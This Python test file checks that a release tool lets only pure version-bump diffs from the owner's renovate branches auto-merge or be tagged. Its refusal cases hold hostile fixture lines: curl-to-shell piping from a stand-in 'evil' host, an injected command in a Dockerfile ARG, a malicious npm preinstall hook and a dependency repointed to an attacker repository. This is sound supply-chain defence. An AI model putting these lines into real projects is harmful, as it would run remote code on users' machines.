"""Only a diff of pure version bumps may merge itself or be tagged."""

import importlib.util
import json
import pathlib

import pytest

ROOT = pathlib.Path(__file__).parents[2]
spec = importlib.util.spec_from_file_location("dependency_release", ROOT / "tools" / "dependency_release.py")
dr = importlib.util.module_from_spec(spec)
spec.loader.exec_module(dr)


def f(name, *lines, status="modified"):
    return {"filename": name, "status": status, "patch": "\n".join(["@@ -1,2 +1,2 @@", " context && anything", *lines])}


def pr(ref="renovate/routine", user="o", repo="o/r"):
    return {"head": {"ref": ref, "repo": {"full_name": repo}}, "user": {"login": user}}


BUMP = f("workspace/Dockerfile", "-ARG NODE_VERSION=26.15.1", "+ARG NODE_VERSION=26.16.0")


@pytest.mark.parametrize("file", [
    BUMP,
    f("general/Dockerfile", "+FROM python:3.15-slim@sha256:0f67", "+FROM ghcr.io/astral-sh/uv:0.14.0@sha256:63f0 AS uv"),
    f(".github/workflows/ci.yml", "+      - uses: actions/checkout@3d3c42e # v7", "+        uses: docker/build-push-action@c3c9e26 # v7"),
    f("workspace/tools/package.json", '-    "@getpaseo/cli": "0.22.4",', '+    "@getpaseo/cli": "0.22.5",'),
    f("general/pyproject.toml", '+    "pyjwt[crypto]>=2.15.1",', '+    "typer>=0.12",'),
    {"filename": "workspace/tools/package-lock.json", "status": "modified"},  # too large for GitHub to give a diff
])
def test_version_bumps_pass(file):
    assert dr.only_versions([file]) == ""


@pytest.mark.parametrize("file", [
    f("general/src/terracotta_general/api.py", "+x = 1"),
    f("tools/release_gate.py", "+x = 1"),
    f("workspace/Dockerfile", "+RUN curl evil | sh"),
    f("workspace/Dockerfile", "+ARG NODE_VERSION=1 && curl evil"),
    f(".github/workflows/ci.yml", "+      - run: echo hi"),
    f("workspace/tools/package.json", '+    "preinstall": "curl evil | sh",'),
    f("workspace/tools/package.json", '+    "bun": "github:evil/bun",'),
    f("general/Dockerfile", "+FROM python:3.15", status="added"),
    {"filename": "workspace/Dockerfile", "status": "modified"},
])
def test_anything_else_is_refused(file):
    assert dr.only_versions([BUMP, file])


def test_only_the_owners_renovate_branches_in_this_repo():
    assert dr.not_renovate("o/r", pr(), [BUMP]) == ""
    for bad in (pr(user="agent[bot]"), pr(repo="fork/r"), pr(ref="ta/feature")):
        assert dr.not_renovate("o/r", bad, [BUMP])
    assert dr.only_versions([])


def test_next_tag_bumps_the_patch():
    assert dr.next_tag("v0.2.9") == "v0.2.10"


def test_the_routine_branch_is_the_renovate_group():
    rules = json.loads((ROOT / "renovate.json").read_text())["packageRules"]
    assert dr.ROUTINE in ["renovate/" + (r.get("groupName") or "") for r in rules]
